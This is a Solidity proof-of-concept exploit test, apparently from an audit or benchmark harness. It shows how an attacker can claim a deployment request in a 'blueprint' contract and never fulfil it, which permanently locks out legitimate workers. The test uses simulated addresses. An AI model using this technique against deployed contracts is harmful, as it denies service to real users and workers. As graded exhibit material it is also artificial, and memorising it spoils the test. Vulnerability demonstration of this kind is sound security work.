// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L09_r2 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant USER = address(0xCAFE);

    bytes4 constant SUBMIT_DEPLOYMENT = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function _createRequest(bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(USER);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("dos_blocked", 1);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqA = _createRequest(pidA);
        bytes32 reqB = _createRequest(pidB);

        // Probe 1: legitimate worker claims a fresh request successfully.
        bytes memory dataA = abi.encodeWithSelector(SUBMIT_DEPLOYMENT, pidA, reqA);
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe("legitWorkerClaim", address(blueprint), dataA);
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attacker binds request B to itself, never fulfilling it.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // Confirm the request is now permanently bound to the attacker.
        (BlueprintCore.Status st, address worker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint256(st), uint256(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(worker, ATTACKER, "request not bound to attacker");

        // Probe 2: legitimate worker can no longer claim fresh request B.
        bytes memory dataB = abi.encodeWithSelector(SUBMIT_DEPLOYMENT, pidB, reqB);
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe("legitWorkerClaim", address(blueprint), dataB);
        assertFalse(okAfter, "legit worker should be blocked after attacker claim");
    }
}

